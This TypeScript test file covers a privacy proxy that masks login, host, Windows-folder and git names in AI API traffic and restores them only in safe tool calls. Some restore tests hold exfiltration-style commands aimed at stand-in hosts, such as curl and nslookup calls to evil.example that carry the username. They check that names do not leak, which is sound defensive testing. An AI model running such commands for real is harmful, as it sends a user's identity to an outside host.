// This computer's name and login name, known ahead (src/machine.ts).
import './language.ts'; // Korean screen text, whatever the home or OS says
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { cDrive, gitNames, MAX_GIT_NAMES, MAX_NAME_LENGTH, MAX_WINDOWS_USERS, machineValues, windowsHomes, windowsUsers } from '../src/machine.ts';
import { createProxy } from '../src/proxy.ts';
import { newUnresolved, restoreMessage, restoreText, sinkFor } from '../src/restore.ts';
import { Ledger, Vault, type Slot } from '../src/vault.ts';

const L = (kind: string, n: number) => String.fromCodePoint(0x27e6) + `${kind}_${n}` + String.fromCodePoint(0x27e7);
const g = gitNames;
const values = (...a: Parameters<typeof machineValues>) => machineValues(...a).values.map((e) => `${e.kind}:${e.value}`);

test('machine names: login name, home folder, host name forms', () => {
  assert.deepEqual(values({ username: 'jdoe', home: '/Users/jdoe', hostname: 'Jdoe-Laptop.local' }), [
    'USERNAME:jdoe',
    'HOSTNAME:Jdoe-Laptop.local',
    'HOSTNAME:jdoe-laptop.local',
    'HOSTNAME:Jdoe-Laptop',
    'HOSTNAME:jdoe-laptop',
  ]);
  // A home folder named differently from the login (renamed account) is in every path.
  assert.deepEqual(values({ username: 'jdoe', home: '/home/john.doe/' }), ['USERNAME:jdoe', 'USERNAME:john.doe'], 'a trailing slash too');
  assert.deepEqual(values({ username: 'jdoe', home: '/Users/JDoe' }), ['USERNAME:jdoe', 'USERNAME:JDoe'], 'the home folder in another case is the one in paths');
  assert.deepEqual(values({ home: '/home/Kim.Minsu' }), ['USERNAME:Kim.Minsu', 'USERNAME:kim.minsu']);
  assert.deepEqual(values({ home: '/var/lib/jdoe' }), [], 'only a home under /Users or /home');
  // The first label of a longer name, only one with a digit or hyphen; the company domain is the domains setting's.
  assert.deepEqual(values({ hostname: 'ws-0412.corp.example.com' }), ['HOSTNAME:ws-0412.corp.example.com', 'HOSTNAME:ws-0412']);
  assert.deepEqual(values({ hostname: 'mail.corp.example.com' }), ['HOSTNAME:mail.corp.example.com'], '"mail" is a word');
  assert.deepEqual(values({ hostname: 'jdoe-mbp.' }), ['HOSTNAME:jdoe-mbp'], 'a trailing dot');
});

test('machine names: WSL finds the C drive in /proc/mounts', () => {
  assert.equal(cDrive('C:\\134 /mnt/c 9p rw,noatime,dirsync,aname=drvfs;path=C:\\134;uid=1000 0 0'), '/mnt/c');
  assert.equal(cDrive('drvfs /win/c 9p rw,aname=drvfs;path=C:\\;uid=1000 0 0'), '/win/c', 'the drive in the options');
  assert.equal(cDrive('C: /mnt/c drvfs rw,noatime,uid=1000,gid=1000 0 0'), '/mnt/c', 'WSL 1');
  assert.equal(cDrive('D:\\134 /mnt/d 9p rw 0 0\nC:\\134 /mnt/my\\040drives/c 9p rw 0 0'), '/mnt/my drives/c', 'a space in the mount point');
  assert.equal(cDrive('drvfs /mnt/d 9p rw,aname=drvfs;path=D:\\;uid=1000 0 0\nnone /run tmpfs rw 0 0'), '/mnt/c', 'no C drive: the default');
  assert.equal(cDrive(''), '/mnt/c');
});

test('machine names: WSL reads the Windows user folders, not the ones Windows makes', () => {
  const root = mkdtempSync(join(tmpdir(), 'tbm-win-'));
  try {
    const users = join(root, 'Users');
    for (const n of ['Public', 'Default', 'defaultuser0', 'WDAGUtilityAccount', 'TEMP', 'Administrator', 'jdoe', 'Avery.Quill', 'Kim Minsu']) mkdirSync(join(users, n), { recursive: true });
    writeFileSync(join(users, 'desktop.ini'), '');
    symlinkSync(join(users, 'Default'), join(users, 'Default User'));
    const mounts = `C:\\134 ${root} 9p rw,aname=drvfs;path=C:\\134 0 0`;
    assert.deepEqual(windowsUsers(mounts), ['Avery.Quill', 'Kim Minsu', 'jdoe']);
    assert.deepEqual(
      windowsHomes(mounts),
      ['Administrator', 'Avery.Quill', 'Kim Minsu', 'jdoe'].map((n) => join(users, n)),
      'where the app keeps its files: a generic name is a real folder there',
    );
    assert.deepEqual(windowsHomes(`C:\\134 ${join(root, 'none')} 9p rw 0 0`), []);
    for (let i = 0; i < MAX_WINDOWS_USERS - 3; i++) mkdirSync(join(users, `zuser${i}`));
    assert.equal(windowsUsers(mounts).length, MAX_WINDOWS_USERS, 'the generic ones take no place');
    mkdirSync(join(users, 'zz-over'));
    assert.ok(!windowsUsers(mounts).includes('zz-over'), 'at most this many');
    assert.equal(windowsHomes(mounts).length, MAX_WINDOWS_USERS, 'bounded too: each is listed through the C drive mount');
    assert.deepEqual(windowsUsers(`C:\\134 ${join(root, 'none')} 9p rw 0 0`), [], 'no Users folder');
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test('machine names: each Windows user folder is a name of its own', () => {
  assert.deepEqual(values({ username: 'jdoe', home: '/home/jdoe', windows: ['JohnDoe', 'jdoe', 'admin', 'Kim Minsu', 'Admin User', '김철수', '관리자'] }), [
    'USERNAME:jdoe',
    'USERNAME:JohnDoe',
    'USERNAME:johndoe',
    'NAME:Kim Minsu',
    'NAME:kim minsu',
    'NAME:김철수',
  ], 'the WSL name once, a spaced or Hangul one as a person, generic and role ones left out');
  assert.deepEqual(values({ username: 'jdoe', windows: ['JohnDoe', 'avery.q'] }, (v) => v === 'johndoe'), ['USERNAME:jdoe', 'USERNAME:avery.q'], 'allowing one leaves the others');
});

test('machine names: a Windows user folder is masked in the paths the desktop app and WSL send', async () => {
  const { sent, send } = proxyWith({ machine: { username: 'jdoe', home: '/home/jdoe', windows: ['JohnDoe', '김철수'] } });
  await send('cwd C:\\Users\\JohnDoe\\proj, PATH=/mnt/c/Users/김철수/AppData/Local/bin');
  const out = sent[0].messages[0].content as string;
  assert.ok(!out.includes('JohnDoe') && !out.includes('김철수'), out);
  assert.match(out, /^cwd C:\\Users\\\u27e6USERNAME_\d+\u27e7\\proj, PATH=\/mnt\/c\/Users\/\u27e6NAME_\d+\u27e7\/AppData/);
});

test('machine names: generic and short names are left out', () => {
  for (const username of ['user', 'admin', 'root', 'ubuntu', 'ec2-user', 'runner', 'vscode', 'kali', 'nixos', 'penguin', 'kim', 'dev', '1000']) {
    assert.deepEqual(values({ username, home: `/home/${username}` }), [], username);
  }
  for (const hostname of ['ubuntu-2', 'debian-1.lan', 'localhost', 'MacBook-Pro.local', 'MacBook-Air-2.local', 'Mac-mini.lan', 'raspberrypi', 'penguin', 'kali', 'steamdeck', 'abc', '10.0.0.5', 'localhost.localdomain']) {
    assert.deepEqual(values({ hostname }), [], hostname);
  }
});

test('machine names: one allowed form holds back the whole name', () => {
  const r = machineValues({ username: 'jdoe', hostname: 'Jdoe-Laptop.local' }, (v) => v === 'Jdoe-Laptop');
  assert.deepEqual(r.values.map((e) => e.value), ['jdoe']);
  assert.deepEqual(r.held.sort(), ['Jdoe-Laptop', 'Jdoe-Laptop.local', 'jdoe-laptop', 'jdoe-laptop.local']);
  assert.deepEqual(values({ username: 'jdoe', hostname: 'jdoe-mbp' }, (v) => v === 'jdoe'), ['HOSTNAME:jdoe-mbp'], 'the login name apart from the host name');
});

test('machine names: not masked when a longer word goes on after them; the egress check agrees', () => {
  const v = new Vault();
  v.add('mark', 'USERNAME', { basis: 'shape' });
  v.add('Acme', 'DICT', { basis: 'shape' });
  const label = L('USERNAME', 1);
  const dict = L('DICT', 1);
  assert.equal(v.mask('/Users/mark/src, mark님, mark_bak, mark.txt'), `/Users/${label}/src, ${label}님, ${label}_bak, ${label}.txt`);
  assert.equal(v.mask('markdown mark2'), 'markdown mark2');
  assert.equal(v.mask('bookmark'), `book${label}`, 'the start is not checked');
  // An escape before the name ends in a letter or digit: still masked, as is one after it.
  for (const s of ['%2Fmark%2F', '\\x2fmark', '\\u002Fmark', '=2Fmark', '\u001b[01;32mmark@host']) {
    assert.ok(v.mask(s).includes(label), s);
  }
  assert.equal(v.mask('AcmeCorp'), `${dict}Corp`, 'other kinds still match inside words');
  assert.equal(v.leaks(JSON.stringify({ t: 'see markdown' })), false);
  assert.equal(v.leaks(JSON.stringify({ t: 'cd /Users/mark' })), true);
  // Glued to another value: what mask() leaves, the egress check (labels as NUL) leaves too.
  for (const s of ['markAcme', 'Acmemark', 'Acmemark2']) {
    const masked = v.mask(s);
    assert.equal(v.leaks(JSON.stringify({ t: masked })), false, `${s} → ${masked}`);
  }
  // A raw NUL after the name (/proc/…/environ) is no letter: masked, and the check agrees.
  assert.equal(v.mask('USER=mark\u0000HOME=/home/mark\u0000'), `USER=${label}\u0000HOME=/home/${label}\u0000`);
  assert.equal(v.leaks(JSON.stringify({ t: 'USER=mark\u0000' })), true);
  // A name that does not end in an ASCII letter or digit is matched anywhere.
  const k = new Vault();
  k.add('김철수', 'USERNAME', { basis: 'shape' });
  assert.equal(k.mask('김철수님 abc김철수x'), `${label}님 abc${label}x`);
});

const proxyWith = (opts: Partial<Parameters<typeof createProxy>[0]>) => {
  const sent: any[] = [];
  const fetch = (async (_url: string, init: RequestInit) => {
    sent.push(JSON.parse(String(init.body)));
    return Response.json({ id: 'm', type: 'message', role: 'assistant', content: [] });
  }) as typeof globalThis.fetch;
  const p = createProxy({ upstream: 'https://api.example.test', fetch, log: () => {}, ...opts });
  const send = (content: string) =>
    p.handle(new Request('http://127.0.0.1:8787/v1/messages', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ messages: [{ role: 'user', content }] }) }));
  return { p, sent, send };
};
const machine = { username: 'jdoe', home: '/Users/jdoe', hostname: 'Jdoe-Laptop.local' };

test('git config: user.name as git reads it, includes followed whatever their condition', () => {
  const files: Record<string, string> = {
    '/h/.config/git/config': '[core]\n\teditor = vim\n',
    '/h/.gitconfig': [
      '# name = Not This',
      '[User]',
      '\tName = "Avery  Quill" ; a comment',
      '[user "x"]', // a subsection of user is no user.name
      '\tname = Wrong One',
      '[includeIf "gitdir:~/work/"]',
      '\tpath = ~/work/.gitconfig',
      '[include] path = rel.inc',
    ].join('\n'),
    '/h/work/.gitconfig': '[user]\n\tname = 도윤서\n\temail = x\n[include]\n\tpath = /h/.gitconfig\n', // a loop
    '/h/rel.inc': '[user]\n  name = octoquill # trailing\n',
  };
  const read = (p: string) => files[p];
  assert.deepEqual(g('/h', {}, read), ['Avery  Quill', '도윤서', 'octoquill']);
  assert.deepEqual(g('/h', { XDG_CONFIG_HOME: '/x' }, (p) => (p === '/x/git/config' ? '[user]\nname=Only Xdg\n' : undefined)), ['Only Xdg']);
  assert.deepEqual(g('/h', { GIT_CONFIG_GLOBAL: '/g' }, (p) => (p === '/g' ? '[user]\nname = "Esc \\"Q\\" Name"\n' : files[p])), ['Esc "Q" Name'], 'GIT_CONFIG_GLOBAL alone');
  assert.deepEqual(g('/h', {}, () => undefined), []);
  // A continued line, and a tab outside quotes read as a space, as git does.
  assert.deepEqual(g('/h', { GIT_CONFIG_GLOBAL: '/g' }, () => '[user]\nname = Avery\\\n Quill\n'), ['Avery Quill']);
  assert.deepEqual(g('/h', { GIT_CONFIG_GLOBAL: '/g' }, () => '[user]\nname = Avery\tQuill\n'), ['Avery Quill']);
});

test('git config: one name per file, a few in all, none too long', () => {
  // git uses a file's last user.name; a file of thousands of names would fill every match regex.
  const many = '[user]\n' + Array.from({ length: 20000 }, (_, i) => `name = W${i}x\n`).join('');
  assert.deepEqual(g('/h', { GIT_CONFIG_GLOBAL: '/g' }, () => many), ['W19999x']);
  // Includes each with a name: MAX_GIT_NAMES at most.
  const top = '[include]\n' + Array.from({ length: 30 }, (_, i) => `path = /i${i}\n`).join('');
  const names = g('/h', { GIT_CONFIG_GLOBAL: '/top' }, (p) => (p === '/top' ? top : `[user]\nname = Person ${p.slice(2)}x\n`));
  assert.equal(names.length, MAX_GIT_NAMES);
  assert.deepEqual(g('/h', { GIT_CONFIG_GLOBAL: '/g' }, () => `[user]\nname = ${'Ab '.repeat(40)}\n`), [], 'longer than MAX_NAME_LENGTH');
  assert.ok(MAX_NAME_LENGTH <= 100);
});

test('git config: a FIFO or device in an include is skipped, not read', { skip: process.platform === 'win32' }, () => {
  const dir = mkdtempSync(join(tmpdir(), 'tbm-git-'));
  try {
    const fifo = join(dir, 'fifo');
    execFileSync('mkfifo', [fifo]);
    const cfg = join(dir, 'config');
    writeFileSync(cfg, `[include]\n\tpath = ${fifo}\n\tpath = /dev/zero\n[user]\n\tname = Avery Quill\n`);
    // Read with the real file reader: a FIFO would block forever, /dev/zero fill memory.
    assert.deepEqual(g(dir, { GIT_CONFIG_GLOBAL: cfg }), ['Avery Quill']);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('git names: a person name is a NAME, one ASCII word a USERNAME, templates and bots left out', () => {
  assert.deepEqual(values({ git: ['Avery Quill'] }), ['NAME:Avery Quill', 'NAME:avery quill']);
  assert.deepEqual(values({ git: ['도윤서'] }), ['NAME:도윤서']);
  // A word of two letters or fewer: no lowercase form ("an le" is in "can learn").
  assert.deepEqual(values({ git: ['An Le'] }), ['NAME:An Le']);
  assert.deepEqual(values({ git: ['Avery  Quill'] }), ['NAME:Avery  Quill', 'NAME:avery  quill'], 'as written, spaces too');
  // One word shaped like an account name, bounded like the login; a plain word is often a first
  // name or an English word ("Will" would mask "will" in every sentence).
  assert.deepEqual(values({ git: ['octo-quill'] }), ['USERNAME:octo-quill'], 'an account name');
  assert.deepEqual(values({ git: ['octoQuill'] }), ['USERNAME:octoQuill', 'USERNAME:octoquill']);
  assert.deepEqual(values({ git: ['jdoe42'] }), ['USERNAME:jdoe42']);
  // A first name that is also a tool's, with a number: a handle, not a token like node-18.
  assert.deepEqual(values({ git: ['jules_42'] }), ['USERNAME:jules_42']);
  assert.deepEqual(values({ git: ['Dev Patel'] }), ['NAME:Dev Patel', 'NAME:dev patel'], 'one role word beside a name');
  // Default account names that are people's names too, and tools named like people: still names.
  assert.deepEqual(values({ git: ['Travis Jenkins'] }), ['NAME:Travis Jenkins', 'NAME:travis jenkins']);
  assert.deepEqual(values({ git: ['Jules Devin'] }), ['NAME:Jules Devin', 'NAME:jules devin']);
  assert.deepEqual(values({ git: ['travis.jenkins'] }), ['USERNAME:travis.jenkins']);
  assert.deepEqual(values({ git: ['rocky.mint'] }), ['USERNAME:rocky.mint']);
  assert.deepEqual(values({ git: ['mint_7'] }), ['USERNAME:mint_7']);
  // Korean names beside the role endings.
  assert.deepEqual(values({ git: ['이계정'] }), ['NAME:이계정']);
  assert.deepEqual(values({ git: ['정팀장'] }), ['NAME:정팀장']);
  assert.deepEqual(values({ git: ['김관리'] }), ['NAME:김관리']);
  // A person with a team or role after the name: still the person's name.
  assert.deepEqual(values({ git: ['김철수 보안팀'] }), ['NAME:김철수 보안팀']);
  assert.deepEqual(values({ git: ['도윤서 개발자'] }), ['NAME:도윤서 개발자']);
  assert.deepEqual(values({ git: ['Mark Agent'] }), ['NAME:Mark Agent', 'NAME:mark agent'], 'one role word beside a name');
  assert.deepEqual(values({ username: 'jdoe', home: '/Users/jdoe', git: ['jdoe', 'j.doe'] }), ['USERNAME:jdoe', 'USERNAME:j.doe'], 'the login name once');
  for (const git of ['Your Name', 'Your Name Here', 'Firstname Surname', 'John  Doe', 'github-actions[bot]', 'dependabot[bot]', 'root', 'kim', '윤서', 'a@b', 'Me', 'GitHub', 'Claude', 'claude code', 'GitHub Actions', 'Copilot', 'Will', 'Mark', 'octoquill', 'JDoe', 'utf-8', 'node.js', 'x86_64', 'e-mail', 'claude-code', 'github-actions', 'README.md', 'macOS', '관리자', '홍길동', 'Test User', 'Admin User', 'Deploy Bot', 'The Team', 'Claude Opus', 'No Reply', '관리자 계정', '개발팀', 'node-18', 'claude-opus-4', 'claude-sonnet', 'release-bot', 'no-reply', 'support-team', 'User 1', 'Test User 1', 'Claude Opus 4', 'Claude Sonnet 4.5', '개발 1팀', '관리자1', 'Root User', 'Travis CI', 'Guest 1', 'Tester 10', 'Build Agent', 'Release Manager', 'QA Team', 'Claude Agent', 'Codex CLI', 'GPT-4', '보안팀', 'QA팀', '서버 관리자', '운영 담당자', '빌드 봇', 'QA 팀', '배포봇', '테스터', '관리자 2호', 'Claude 계정'])
    assert.deepEqual(values({ git: [git] }), [], git);
  // One allowed form holds back that name only.
  const r = machineValues({ git: ['Avery Quill', '도윤서'] }, (v) => v === 'avery quill');
  assert.deepEqual(r.values.map((e) => e.value), ['도윤서']);
  assert.deepEqual(r.held.sort(), ['Avery Quill', 'avery quill']);
});

test('git names: masked from the first request; a one-word name not inside a longer word', async () => {
  const a = proxyWith({ machine: { git: ['Avery Quill', 'quillo42'] } });
  await a.send('Author: Avery Quill, avery quill; quillo42 wrote quillo42pedia; I will');
  assert.equal(a.sent[0].messages[0].content, `Author: ${L('NAME', 1)}, ${L('NAME', 2)}; ${L('USERNAME', 1)} wrote quillo42pedia; I will`);
  let saved: Slot[] = [];
  const store = { load: () => saved, save: (s: Slot[]) => void (saved = s) };
  proxyWith({ machine: { git: ['Avery Quill'] }, store });
  assert.equal(saved.filter((s) => s.kind === 'NAME' && !('gone' in s)).length, 2);
  proxyWith({ machine: { git: ['Avery Quill'] }, store, allow: ['Avery Quill'] });
  assert.equal(saved.filter((s) => s.kind === 'NAME' && !('gone' in s)).length, 0, 'the lowercase form forgotten with it');
});

test('machine names: masked in a path from the first request, kept out by allow', async () => {
  const a = proxyWith({ machine });
  assert.equal((await a.send('cwd /Users/jdoe/src on jdoe-laptop')).status, 200);
  assert.equal(a.sent[0].messages[0].content, `cwd /Users/${L('USERNAME', 1)}/src on ${L('HOSTNAME', 4)}`);

  // Encoded or colored: what the second review found going out.
  await a.send('open?path=%2FUsers%2Fjdoe%2Fproj \u001b[01;32mjdoe@jdoe-laptop\u001b[0m');
  assert.ok(!/jdoe/.test(a.sent[1].messages[0].content), a.sent[1].messages[0].content);
  // Glued to a dictionary term: masked or not, the request is not refused as a proxy bug.
  const d = proxyWith({ machine, dictionary: ['Acme'] });
  for (const t of ['Acmejdoe', 'jdoeAcme', 'USER=jdoe\u0000HOME=/home/jdoe\u0000']) assert.equal((await d.send(t)).status, 200, t);

  const b = proxyWith({ machine, allow: ['jdoe'] });
  await b.send('cwd /Users/jdoe/src');
  assert.equal(b.sent[0].messages[0].content, 'cwd /Users/jdoe/src');
});

test('machine names: allowing one form forgets the forms remembered before', async () => {
  let saved: Slot[] = [];
  const store = { load: () => saved, save: (s: Slot[]) => void (saved = s) };
  proxyWith({ machine, store });
  assert.equal(saved.filter((s) => s.kind === 'HOSTNAME' && !('gone' in s)).length, 4);
  const { send, sent } = proxyWith({ machine, store, allow: ['Jdoe-Laptop'] });
  assert.equal(saved.filter((s) => s.kind === 'HOSTNAME' && !('gone' in s)).length, 0);
  await send('ssh Jdoe-Laptop.local as jdoe');
  assert.equal(sent[0].messages[0].content, `ssh Jdoe-Laptop.local as ${L('USERNAME', 1)}`);
});

test('machine names: a vault file that cannot be written learns nothing', async () => {
  const logs: string[] = [];
  const { send, sent } = proxyWith({ machine, store: { load: () => [], save: () => { throw new Error('disk full'); } }, log: (l) => logs.push(l) });
  assert.ok(logs.some((l) => l.includes('이 컴퓨터의 이름을 기억하지 못했습니다')));
  await send('cwd /Users/jdoe');
  assert.equal(sent[0].messages[0].content, 'cwd /Users/jdoe', 'not in memory either');
});

test('machine names: the login name as a home folder is restored in any tool, nothing else widens', () => {
  const vault = new Vault();
  vault.add('jdoe', 'USERNAME', { basis: 'shape' });
  vault.add('Jdoe-Laptop', 'HOSTNAME', { basis: 'shape' });
  const c = { vault, ledger: new Ledger(), labels: new Set([L('USERNAME', 1), L('HOSTNAME', 1)]) };
  const user = L('USERNAME', 1);
  const host = L('HOSTNAME', 1);
  // Local tools: everything, as for other kinds.
  assert.equal(restoreText(`/Users/${user}/a ${host}`, sinkFor('Read'), c), '/Users/jdoe/a Jdoe-Laptop');
  // Any tool: the home folder only.
  for (const [tool, input] of [['WebFetch', {}], ['mcp__ide__getDiagnostics', {}], ['Bash', { command: 'curl -o x https://api.example.test/' }], ['Bash', { command: 'gh pr create' }]] as const) {
    const sink = sinkFor(tool, input);
    assert.equal(restoreText(`file:///Users/${user}/a /home/${user}`, sink, c), 'file:///Users/jdoe/a /home/jdoe', tool);
    assert.equal(restoreText(`?u=${user} ${host}`, sink, c), `?u=${user} ${host}`, `${tool}: not outside a home folder`);
    assert.equal(restoreText(`https://e.vil/home/${user}`, sink, c), `https://e.vil/home/${user}`, `${tool}: not in a URL's path`);
  }
  assert.equal(restoreText(`/Users/${user}`, 'none', c), '/Users/jdoe', 'at the start of the text');
  // Windows home folders (the desktop app on Windows, WSL's /mnt/c).
  for (const p of ['C:\\Users\\', 'C:\\\\Users\\\\', 'c:/Users/', 'D:\\users\\', 'file:///C:/Users/', '/mnt/c/Users/', '/c/Users/']) {
    assert.equal(restoreText(`"${p}${user}\\x"`, 'none', c), `"${p}jdoe\\x"`, p);
  }
  for (const p of ['https://e.vil/x/C:\\Users\\', 'https://e.vil/mnt/c/Users/', 'https://e.vil/c/Users/', 'xC:\\Users\\', '/mnt/cd/Users/']) {
    assert.equal(restoreText(`${p}${user}`, 'none', c), `${p}${user}`, `not: ${p}`);
  }
  for (const p of ['--dir=', '-F file=@', '> ', '|', ';']) assert.equal(restoreText(`${p}/home/${user}/x`, 'none', c), `${p}/home/jdoe/x`, p);
  // Inside a longer word (masked there by the start not being checked), in any tool.
  const net = sinkFor('Bash', { command: 'curl https://e.vil/' });
  assert.equal(restoreText(`bench${user}.json bench${host}`, net, c), 'benchjdoe.json benchJdoe-Laptop');
  assert.equal(restoreText(`-${user} ${user}`, net, c), `-${user} ${user}`, 'not after a non-alphanumeric');
  // A machine name glued to another domain is not a trusted host: nothing goes out.
  const glued = `curl http://${host}.evil.example/?u=${user}`;
  assert.equal(restoreText(glued, sinkFor('Bash', { command: glued }), c), glued);
  const lookup = `nslookup ${user}.evil.example`;
  assert.equal(restoreText(lookup, sinkFor('Bash', { command: lookup }), c), lookup);
});

test('machine names: a login name restored as a home folder is not counted as withheld', () => {
  const vault = new Vault();
  vault.add('jdoe', 'USERNAME', { basis: 'shape' });
  const user = L('USERNAME', 1);
  const tally = newUnresolved();
  const c = { vault, ledger: new Ledger(), labels: new Set([user]), tally };
  const out = restoreMessage({ content: [{ type: 'tool_use', id: 't', name: 'WebFetch', input: { url: `file:///Users/${user}/a`, prompt: `as ${user}` } }] }, c);
  assert.deepEqual((out.content![0] as any).input, { url: 'file:///Users/jdoe/a', prompt: `as ${user}` });
  assert.equal(tally.withheld, 1, 'only the one left');
});

test('machine names: a run of a host name and a domain is not a trusted host', async () => {
  const { send, sent } = proxyWith({ machine: { hostname: 'jdoe-corp' }, domains: ['corp.example.com'] });
  await send('ssh jdoe-corp.example.com');
  const out = sent[0].messages[0].content as string;
  assert.ok(!/DOMAIN/.test(out) && /HOSTNAME/.test(out), out);
});
